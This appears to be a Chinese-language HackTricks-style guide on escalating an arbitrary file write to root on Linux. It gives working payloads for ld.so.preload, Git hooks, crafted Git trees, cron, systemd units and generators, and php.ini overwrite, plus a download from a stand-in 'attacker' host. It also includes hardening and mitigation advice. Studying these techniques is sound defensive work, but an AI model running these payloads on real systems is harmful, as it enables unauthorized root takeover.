# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>任意文件写入 root

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload` 是一个系统级共享对象列表，动态链接器会在其他共享对象之前加载其中的对象。安全执行模式会对预加载施加额外限制，因此像 `/tmp/pe.so` 这样的库路径并非通用的 SUID 二进制利用手法。\
如果你能创建或修改该文件，那么加载它的进程就会在加载其他共享对象之前先加载其中列出的库，从而允许在该进程的上下文中执行代码。<sup>[[12]](#references)</sup>

例如：`echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>将 OCR 输出作为受限文件写入

如果 OCR 服务允许调用者选择保存的文件名，就能将识别出的图像文本转化为一种**受限文件写入**原语。保存的字节是识别出的文本，而不是图像字节，因此请检查 OCR 输出是否存在语法错误。如果允许写入的目标位置可由 Web 执行，且允许使用 `.php` 文件名，那么请求该文本文件时就可能执行其中的内容。在 MakeSense 中，一个可从本地访问的 OCR 应用将文本保存在 `/saved/` 下；随后，以 root 身份运行的 PHP 服务器将保存的文件作为 root 执行。写入范围仅限于该目录，没有证据表明存在路径遍历。<sup>[[37]](#references)</sup>

执行时获得的权限属于**提供 PHP 服务的进程**，而不一定属于 OCR 写入进程。确认目标位置的执行映射和运行时身份；如果 OCR 写入进程以 root 身份运行，而 Web 服务器权限不足，那么 PHP 并不会因此以 root 身份运行。<sup>[[37]](#references)</sup> 对比直接的[Web 根目录上传模式](../../pentesting-web/file-upload/)。

### <span class="translation-source-anchor" id="git-hooks"></span>Git 钩子

**Git 钩子**是针对仓库事件运行的可执行脚本，包括提交和合并操作。如果**特权脚本或用户**执行这些操作，而攻击者能够**写入 `.git` 文件夹**，就可以利用钩子进行**权限提升**。<sup>[[13]](#references)</sup>

例如，可以在 Git 仓库的 **`.git/hooks`** 中**生成一个脚本**，使其在每次创建新提交时都执行：

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>特权 Git 树导出中的路径遍历

特权同步程序可能会跳过检出操作，而是使用 `git ls-tree` 枚举受攻击者影响的仓库，使用 `git cat-file` 读取每个 blob，将报告的路径名与暂存目录拼接，然后自行写入文件。如果它同时使用 `-c safe.directory=*`（禁用 Git 对不同所有者仓库的防护），又不检查目标路径是否位于允许范围内，就会导致**以同步程序的权限任意写入文件**。绝对树条目名称会导致 Python 的 `os.path.join(stage, name)` 丢弃 `stage`；相对名称中包含 `../` 时，文件系统解析路径后也会造成越界。由于应用程序直接写出原始树，而不是让 Git 检出它，检出时对路径名的拒绝机制无法保护最终写入位置。<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

在 root 服务、定时任务、部署代理、模板导入器以及备份/还原任务中查找这种代码结构：<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

树条目的编码形式为 `<mode> SP <name> NUL <raw object ID>`。`git hash-object --literally` 选项会有意允许普通解析或 `git fsck` 可能拒绝的对象数据，因此可以用一次性克隆构造一个文件名为绝对目标路径的树。此示例会创建一个 cron 文件 blob，将精心构造的树封装进提交，并将一个分支移至该提交；要利用此问题，仍须有权限更新特权任务所使用的仓库，并且 Git 服务器必须接受格式错误的对象。<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

加固措施必须同时涵盖仓库接收和最终文件系统操作：<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- 将 `safe.directory=*` 替换为服务必须信任的确切仓库列表；在可行时，以非 root 权限运行仓库处理。
- 在物化之前，拒绝绝对路径名以及任何 `.` 或 `..` 路径分量。路径拼接后，对其进行规范化，并验证目标仍位于预期根目录之下。
- 避免先检查再打开所导致的符号链接竞态：相对于可信目录描述符打开文件；在 Linux 上，对于攻击者可控的路径，使用 `openat2()`，并配合 `RESOLVE_BENEATH` 和 `RESOLVE_NO_SYMLINKS`。
- 优先在隔离目录中执行常规检出，而不是根据 plumbing 命令的输出重新实现检出。如果必须接收原始对象，请启用接收端验证，例如 `receive.fsckObjects=true`；不要降低拒绝精心构造树所需的路径名相关 `receive.fsck.*` 检查项的级别。

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>特权配置部署

一些管理服务会将预期的系统状态存储在配置文件中，之后再以更高权限部署该状态。例如，[openmediavault 将配置存储在 `/etc/openmediavault/config.xml`](https://docs.openmediavault.org/en/7.x/faq.html) 中，其 [RPC 接口](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html)可应用服务更改。如果低权限账户能够写入或替换该文件，请检查它是否也能请求经过授权的部署，以及所选模块是否会以 root 身份使用已更改的字段。SSH 账户密钥、计划任务和软件包安装各有不同的前提条件；仅仅存在某个文件或 XML 文件可写，并不能证明其中任何一种情况成立。检查文件及其父目录的权限、调用者所属的组和 RPC 授权、已安装版本以及实际使用方；枚举期间不要编辑配置或调用应用操作。

位于 `/etc/fail2ban/action.d/` 下的 Fail2Ban 动作定义也是一道特权配置边界。能够写入并搜索该目录的用户可能可以替换动作定义或添加覆盖项，但仅凭目录权限无法证明可执行代码。请确认已启用的 jail 确实选择了受影响的动作、Fail2Ban 服务以更高权限执行该动作，并且之后会进行经授权的重新加载或重启，且出现匹配的封禁事件。如果无关的 sudo 权限并未针对确切的服务调用，或更改后的定义未被加载，那么该重启 Fail2Ban 的权限就无关紧要。[Fail2Ban 的动作配置](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5)说明了动作目录与 jail 之间的关系；其[示例动作](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf)表明，封禁时会以服务用户的权限运行 `actionban`。枚举期间只检查权限和有效配置，不要修改动作或触发封禁。

当已启用的 Fail2Ban jail 使用通过 WHOIS 丰富信息的邮件动作时，还存在另一道边界。[CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm) 涉及将不可信的 WHOIS 文本通过管道传递给 GNU mailutils 的 `mail`；其转义处理可能会执行命令。如果低权限文件写入者能够更改**所选 WHOIS 客户端**的服务器覆盖配置，就可能影响响应；[Debian 的 `whois.conf(5)`](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) 介绍了这样一个文件，但其路径和用途因安装方式而异。检查生效的 jail/动作、服务身份、实际使用的 WHOIS 客户端及配置路径、邮件实现、响应控制，以及已安装的厂商修复或回移补丁。WHOIS 配置文件可写、安装了某个 Fail2Ban 版本，或存在邮件动作，都不足以证明这条攻击链成立；被动枚举时应避免查询外部服务器或触发封禁。

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>TFTP 文件创建与特权软件包钩子

当可访问的 TFTP 服务以 root 身份运行 **实际生效的** tftpd-hpa 设置、将文件系统根目录设为 `--secure` 目录并启用 `--create` 时，就可能跨越容器或本地用户边界。[tftpd-hpa 手册](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html)介绍了文件创建和用户选项。这可能允许在特权配置目录中创建新文件，包括 `/etc/apt/apt.conf.d/`；但已有文件仍可能无法被替换。[APT 配置手册](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html)介绍了 `APT::Update::Pre-Invoke` 命令。以 root 身份运行的 `apt update` **只有在**读取新的配置文件时，才会成为权限更高的使用方。确认正在运行的守护进程的实际参数和身份、网络可达性及过滤规则、目标目录的创建策略、APT 的有效配置范围，以及之后是否会以特权身份调用。仅有默认文件、可写的目标目录或计划执行的 APT 命令，都不足以证明整条路径成立。被动排查应只读取范围受限的本地配置和元数据，不上传文件，也不调用 APT。

### <span class="translation-source-anchor" id="cron--time-files"></span>Cron 与时间文件

如果你能**写入由 root 执行的 cron 相关文件**，通常就能在下次任务运行时执行代码。值得关注的目标包括：<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- root 自己的 crontab，位于 `/var/spool/cron/` 或 `/var/spool/cron/crontabs/`
- `systemd` 定时器及其触发的服务

快速检查：

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

常见的滥用路径：

- 向 `/etc/crontab` 或 `/etc/cron.d/` 中的文件**追加一项新的 root cron 任务**
- **替换脚本**：替换已由 `run-parts` 执行的脚本
- 通过修改现有定时器启动的脚本或二进制文件，**植入后门**

最简 cron 载荷示例：

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

如果你只能写入 `run-parts` 使用的 cron 目录，可以在其中放置一个可执行文件：

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- `run-parts` 通常会忽略文件名中带点的文件，因此应使用 `backup` 这样的名称，而不是 `backup.sh`。<sup>[[15]](#references)</sup>
- 有些系统使用 `systemd` 定时器而非传统 cron，但滥用思路相同：**修改 root 之后将要执行的内容**。<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>服务与套接字文件

如果你能编写 **`systemd` 单元文件**或它们引用的文件，那么重新加载并重启该单元，或等待服务/套接字激活路径触发，就可能以 root 身份执行代码。<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

还要检查对系统单元目录本身的写入和搜索权限，包括 ACL：即使禁止读取/列出目录，用户仍可能在 `/etc/systemd/system` 中创建新单元。仅有该路径并不会启动任何东西。请确认系统管理器会加载这个新单元，调用者对其名称拥有有效且可获得 root 权限的 `systemctl start` 或 `restart` 授权（或存在其他特权激活路径）， 并且服务以预期身份运行。磁盘上已更改的现有已加载单元可能需要执行 `daemon-reload`；新命名单元的加载行为则有所不同。在认定通配符重启规则足够之前，请仔细检查 sudo 参数和排除项。请参阅 [systemd 单元搜索路径](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html)和 [systemctl 加载与重新加载语义](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html)。

值得关注的目标包括：

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- `/etc/systemd/system/<unit>.d/*.conf` 中的 drop-in 覆盖文件
- 由 `ExecStart=`、`ExecStartPre=`、`ExecStartPost=` 引用的服务脚本/二进制文件
- 由 root 服务加载的可写 `EnvironmentFile=` 路径

快速检查：

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

常见的滥用路径：

- 在你可修改的、由 root 拥有的服务单元中**覆盖 `ExecStart=`**
- **添加 drop-in 覆盖文件**，设置恶意的 `ExecStart=`，并先清除旧设置
- **在后门脚本/二进制文件中植入后门**，即该单元已引用的文件
- 通过修改收到连接时启动的对应 `.service` 文件，**劫持由套接字激活的服务**

恶意覆盖文件示例：

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

典型激活流程：

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

如果你无法自行重启服务，但可以编辑由套接字激活的单元，那么你可能只需**等待客户端连接**，就能触发被植入后门的服务以 root 身份执行。<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>systemd 生成器目录

**系统生成器**是系统管理器在加载单元文件之前启动的可执行程序，无论是在启动期间还是配置重新加载时都会运行。因此，对系统生成器目录（或现有可执行生成器）的写入权限可直接用于以 root 身份执行代码；如果审计只检查 `*.service` 和 `*.timer` 文件，就很容易忽略这一点。<sup>[[35]](#references)[[36]](#references)</sup>

通常的搜索顺序是 `/run/systemd/system-generators/`、`/etc/systemd/system-generators/`、`/usr/local/lib/systemd/system-generators/` 和 `/usr/lib/systemd/system-generators/`（某些发行版通过 `/usr` 合并机制提供 `/lib/systemd/system-generators/`）。较早目录中同名的可执行文件会遮蔽较晚目录中的文件。不要将这些**输入可执行文件目录**与 `/run/systemd/generator`、`/run/systemd/generator.early` 和 `/run/systemd/generator.late` 混淆，后者存放生成器生成的临时单元输出。<sup>[[35]](#references)</sup>

快速检查：

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

新创建的生成器必须设置可执行位。如果写入原语能控制字节但不能控制权限模式，应以已有的可执行生成器为目标；就地截断通常会保留其元数据。如果目录本身可写，则创建新条目并将其标记为可执行。<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

对 **系统**管理器触发 `systemctl daemon-reload` 需要适当的授权，但这会重新运行所有系统生成器；否则，请等待特权用户执行重新加载、软件包操作或重启。用户生成器目录（如 `~/.config/systemd/user-generators/`）由用户管理器执行，**本身不会**提供 root 权限。<sup>[[35]](#references)</sup>

进行加固和排查时，应检查每个路径组件及其 ACL，而不只是最终权限位；应建立生成器哈希值和软件包所有权基线，并针对所有系统生成器输入目录中的创建、重命名、内容或权限变更发出警报。监控写入操作很重要，因为一次性生成器可能在执行后删除自身，而 `/run/systemd/generator*` 下生成的单元树会在下次重新加载时重建。<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>覆盖特权 PHP 沙箱使用的受限 `php.ini`

某些自定义守护进程会通过使用**受限的 `php.ini`** 运行 `php` 来验证用户提供的 PHP 代码（例如 `disable_functions=exec,system,...`）。如果沙箱代码仍具有**任何写入原语**（如 `file_put_contents`），并且你能够访问守护进程使用的**确切 `php.ini` 路径**， 你就可以**覆盖该配置**以解除限制，然后提交第二个载荷，以提升后的权限运行。<sup>[[2]](#references)</sup>

典型流程：

1. 第一个载荷覆盖沙箱配置。
2. 危险函数重新启用后，第二个载荷执行代码。

最简示例（替换为守护进程使用的路径）：

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

如果守护进程以 root 身份运行（或使用 root 所有的路径进行验证），第二次执行就会获得 root 权限上下文。当沙箱运行时仍能写入文件时，这本质上就是通过**覆盖配置实现权限提升**。

### binfmt_misc

`binfmt_misc` 会在 `/proc/sys/fs/binfmt_misc` 下公开注册项；每个注册项都将文件类型模式与一个解释器关联起来。权限影响取决于谁可以更改注册项，以及之后由哪个进程执行匹配的文件，因此在将其视为权限提升途径之前，应先核实这些要求。<sup>[[21]](#references)</sup>

具有 `CAP_DAC_OVERRIDE` 的可执行辅助程序也可能构成另一条注册途径：如果它接受调用者控制的数据并将其写入 `/proc/sys/fs/binfmt_misc/register`，即使调用者无法直接写入该节点也不例外。检查辅助程序的输入和写入行为，但在枚举过程中不要执行它。如果注册规则使用 `C` 标志，解释器会获得基于匹配二进制文件的凭据；因此，匹配到由 root 所有的 SUID 文件时，调用者控制的解释器可能会以 root 身份运行。确认 `binfmt_misc` 的挂载和注册策略、辅助程序的有效能力、确切的规则和解释器路径、SUID 目标是否可执行，以及 `no_new_privs` 或 `nosuid` 挂载是否会抑制 SUID 身份转换。单独的 capability 位或嵌入式路径字符串只能作为审查线索。<sup>[[21]](#references)</sup>有关 SUID 抑制条件，请参阅 [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html)。

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>覆盖架构处理程序（如 http: 或 https:）

桌面环境使用 MIME 关联和桌面条目来为 URI 方案选择应用程序；能够写入相关的每用户配置目录和桌面条目目录的攻击者，可以将这些方案重定向到其控制的启动器。通过修改 `$HOME/.config/mimeapps.list` 文件，将 HTTP 和 HTTPS URL 处理程序指向恶意文件（例如，`x-scheme-handler/http=evil.desktop` 和 `x-scheme-handler/https=evil.desktop`）， 用户点击后即可调用该桌面条目。<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>Root 执行用户可写的脚本/二进制文件

如果特权工作流运行类似 `/bin/sh /home/username/.../script` 的命令（或运行位于非特权用户所有的目录中的任何二进制文件），你就可以劫持它：<sup>[[1]](#references)</sup>

- **检测执行行为：** 使用 pspy 监控进程，捕捉 root 调用用户可控路径的情况。<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **确认可写性：** 确保目标文件及其目录均由你的用户所有或可由你的用户写入。
- **劫持目标：** 备份原始二进制文件/脚本，并放入一个可创建 SUID shell（或执行其他 root 操作）的有效载荷，然后恢复权限：

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **触发特权操作**（例如，按下会启动辅助程序的 UI 按钮）。当 root 再次执行被劫持的路径时，使用 `./rootshell -p` 获取提权后的 shell。

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>仅修改页缓存中的特权二进制文件

某些内核漏洞不会修改**磁盘上的**文件。相反，它们只允许你修改可读文件的**页缓存副本**。如果目标是 **setuid** 或以其他方式由 **root 执行**的二进制文件，那么下一次执行时可能会运行内存中由攻击者控制的字节并提升权限，即使磁盘上的文件哈希没有变化。<sup>[[3]](#references)[[4]](#references)</sup>

可以将其视为一种**仅在运行时生效的文件写入原语**：<sup>[[3]](#references)</sup>

- **磁盘保持干净**：inode 和磁盘上的字节不会改变
- **内存已被篡改**：读取/执行缓存页的进程会获得攻击者修改后的内容
- **效果是暂时的**：重启或缓存被逐出后，修改就会消失

这种原语介于经典的**任意文件写入**和较早的 **页缓存滥用**漏洞（如 Dirty COW / Dirty Pipe）之间：<sup>[[3]](#references)</sup>

- Dirty COW 依赖竞态条件
- Dirty Pipe 受到写入位置的限制
- 如果易受攻击的路径允许直接写入由文件支持的缓存页，那么仅针对页缓存的原语可能更可靠

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>通用提权流程

1. 获取一种内核原语，能够写入**由文件支持的页缓存页**
2. 将其用于一个**可读取的特权二进制文件**或其他由 root 执行的文件
3. 在页面从缓存中被驱逐**之前**触发执行
4. 在磁盘上的文件看起来仍未被修改时，以 root 身份执行代码

典型的高价值目标：

- **setuid-root** 二进制文件
- 由**root 服务**启动的辅助程序
- 通常从**共享主机内核／页缓存的容器**中执行的二进制文件

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>AF_ALG + `splice()` 示例路径

Copy Fail（CVE-2026-31431）是这类问题的一个典型示例。易受攻击的路径位于 Linux 加密用户空间 API（`AF_ALG` / `algif_aead`）中：<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` 可以将可读文件中的页缓存页面引用移入加密 TX 散列表
- 原地 `algif_aead` 解密路径复用了源缓冲区和目标缓冲区
- 随后，`authencesn` 写入目标标签区域
- 如果该区域仍引用由 splice 引入、由文件支持的页面，写入就会落到**目标文件的页缓存**中

因此，值得关注的并非 CVE 本身，而是这种模式：

- **将由文件支持的缓存页面送入内核子系统**
- 让该子系统**将它们视为可写输出**
- 在内存中触发一次小范围、可控的覆写

公开的 PoC 使用重复的**4 字节写入**，在内存中修补 `/usr/bin/su`，然后执行它。<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>ESP / XFRM + netfilter TEE 克隆示例路径

DirtyClone（CVE-2026-43503）展示了同一种**仅通过页缓存写入并提权**模式的另一种变体，但这次写入目标是**IPsec ESP 解密**，而非 `AF_ALG`。<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

关键技术是**元数据洗白步骤**：

- `splice()` 将一个**只读、由文件支持的页缓存页面**放入 ESP-in-UDP 数据包
- 原始的 DirtyFrag 缓解措施会为该 skb 设置 `SKBFL_SHARED_FRAG` 标记，使 `esp_input()` 在解密**之前先进行复制**
- netfilter `TEE` 通过 `nf_dup_ipv4()` -> `__pskb_copy_fclone()` 复制数据包
- 克隆保留了**相同的物理页缓存引用**，但丢失了`SKBFL_SHARED_FRAG`
- `esp_input()`随后会将克隆视为安全，并在文件支持的页面上执行**原地`cbc(aes)`解密**

因此，审查者需要吸取的教训不止适用于这个 CVE：如果某项缓解措施依赖**skb/页面元数据**来判断操作前是否必须先复制，那么任何**保留底层页面却丢弃元数据的克隆/复制路径**，都可能在不知不觉中重新开放写入原语。

典型的利用流程：

1. 执行`unshare(CLONE_NEWUSER | CLONE_NEWNET)`，以在私有网络命名空间中获得 **`CAP_NET_ADMIN`**
2. 启用回环接口，并在`mangle/OUTPUT`中安装**netfilter `TEE`规则**
3. 通过`NETLINK_XFRM`安装**XFRM ESP 传输模式 SA**
4. 将每个目标 4 字节字编码到 SA 的`seq_hi`字段中（DirtyFrag 的字选择技巧）
5. 发送拼接后的 ESP-in-UDP 数据包，使**TEE 克隆**到达`esp_input()`并执行**原地**解密
6. 重复此过程，直到`/usr/bin/su`或其他特权可执行文件的页缓存副本中包含攻击者控制的代码

从实际效果看，这与`AF_ALG`示例相同：磁盘上的文件保持完好，但`execve()`会使用**被篡改的页缓存字节**并获得 root 权限。<sup>[[8]](#references)[[9]](#references)</sup>

此变体可通过以下方式检查是否暴露：

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

此处短期缩小攻击面的方法也取决于具体路径：升级到包含`48f6a5356a33`的内核即可修复克隆路径， 而阻止`xt_TEE`自动加载可移除**标志位洗白步骤**，阻止`esp4` / `esp6`则可移除**解密入口**。<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>暴露情况与排查

如果怀疑存在此类漏洞，不要只依赖磁盘完整性检查。还应检查：

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

以下配置值可区分可加载接口与内核内置接口；加密构建规则会将`CONFIG_CRYPTO_USER_API_AEAD`映射到`algif_aead`。<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`：`algif_aead`可能作为模块加载或卸载
- `CONFIG_CRYPTO_USER_API_AEAD=y`：该接口已内置于内核
- setuid 二进制文件是很好的目标，因为仅修改页缓存就可能足以将本地立足点变成 root 权限

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>缩小`algif_aead`路径的攻击面

如果易受攻击的接口由可加载模块提供：<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

如果它被编译进内核，一些披露报告称可通过以下方式阻止初始化路径：<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

对于其他内核 LPE，也值得记住这类缓解方法：如果利用依赖某个特定的可选接口，那么禁用或列入黑名单封锁该接口，即使尚无法完整升级内核，也能切断利用路径。<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [HTB Bamboo——劫持在用户可写 PaperCut 目录中以 root 身份执行的脚本](https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html)
- [2] [HTB：Gavel](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [3] [Tenable：Copy Fail (CVE-2026-31431) 常见问题](https://www.tenable.com/blog/copy-fail-cve-2026-31431-frequently-asked-questions-about-linux-kernel-privilege-escalation)
- [4] [Openwall 关于 CVE-2026-31431 的 oss-security 披露](https://www.openwall.com/lists/oss-security/2026/04/29/23)
- [5] [Linux stable 修复：crypto: algif_aead - 恢复为非原位操作](https://git.kernel.org/stable/c/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5)
- [6] [Copy Fail — CVE-2026-31431 安全公告](https://copy.fail/)
- [7] [Theori / Xint 技术分析](https://xint.io/blog/copy-fail-linux-distributions)
- [8] [DirtyClone 仓库 / README](https://github.com/rafaeldtinoco/security/tree/main/exploits/dirtyclone)
- [9] [JFrog：剖析并利用 Linux LPE 变种 DirtyClone (CVE-2026-43503)](https://research.jfrog.com/post/dissecting-and-exploiting-linux-lpe-variant-dirtyclone-cve-2026-43503/)
- [10] [Linux 修复：net: skb：在 `SKBFL_SHARED_FRAG` 中保留 `__pskb_copy_fclone()` (`48f6a5356a33`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=48f6a5356a33)
- [11] [Linux 早期缓解措施：为拼接的 UDP 数据包设置 `SKBFL_SHARED_FRAG` (`f4c50a4034e6`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=f4c50a4034e6)
- [12] [ld.so(8) — Linux 手册页](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [13] [Git Hooks](https://git-scm.com/book/en/v2/Customizing-Git-Git-Hooks)
- [14] [crontab(5) — Linux 手册页](https://man7.org/linux/man-pages/man5/crontab.5.html)
- [15] [run-parts(8) — Debian 手册页](https://manpages.debian.org/bookworm/debianutils/run-parts.8.en.html)
- [16] [systemd.service](https://github.com/systemd/systemd/blob/main/man/systemd.service.xml)
- [17] [systemd.socket](https://github.com/systemd/systemd/blob/main/man/systemd.socket.xml)
- [18] [systemd.unit](https://github.com/systemd/systemd/blob/main/man/systemd.unit.xml)
- [19] [systemd.exec](https://github.com/systemd/systemd/blob/main/man/systemd.exec.xml)
- [20] [systemd.timer](https://github.com/systemd/systemd/blob/main/man/systemd.timer.xml)
- [21] [binfmt_misc — Linux 内核文档](https://www.kernel.org/doc/html/latest/admin-guide/binfmt-misc.html)
- [22] [MIME 应用程序关联](https://specifications.freedesktop.org/mime-apps/1.0.1/file.html)
- [23] [Shared MIME-info 规范](https://specifications.freedesktop.org/shared-mime-info/latest-single/)
- [24] [Desktop Entry 规范](https://specifications.freedesktop.org/desktop-entry/latest-single/)
- [25] [pspy](https://github.com/DominicBreuker/pspy)
- [26] [Kconfig 语言](https://docs.kernel.org/kbuild/kconfig-language.html)
- [27] [Linux 加密 Makefile](https://raw.githubusercontent.com/torvalds/linux/master/crypto/Makefile)
- [28] [CERT VU#260001：Linux 内核 AF_ALG 页面缓存漏洞](https://kb.cert.org/vuls/id/260001)
- [29] [modprobe(8) — Linux 手册页](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [30] [0xdf — HTB：Nexus](https://0xdf.gitlab.io/2026/09/02/htb-nexus.html)
- [31] [Git `hash-object` documentation](https://git-scm.com/docs/git-hash-object)
- [32] [Git `ls-tree` documentation](https://git-scm.com/docs/git-ls-tree)
- [33] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [34] [`openat2(2)` — Linux 手册页](https://man7.org/linux/man-pages/man2/openat2.2.html)
- [35] [systemd 生成器文档](https://github.com/systemd/systemd/blob/main/man/systemd.generator.xml)
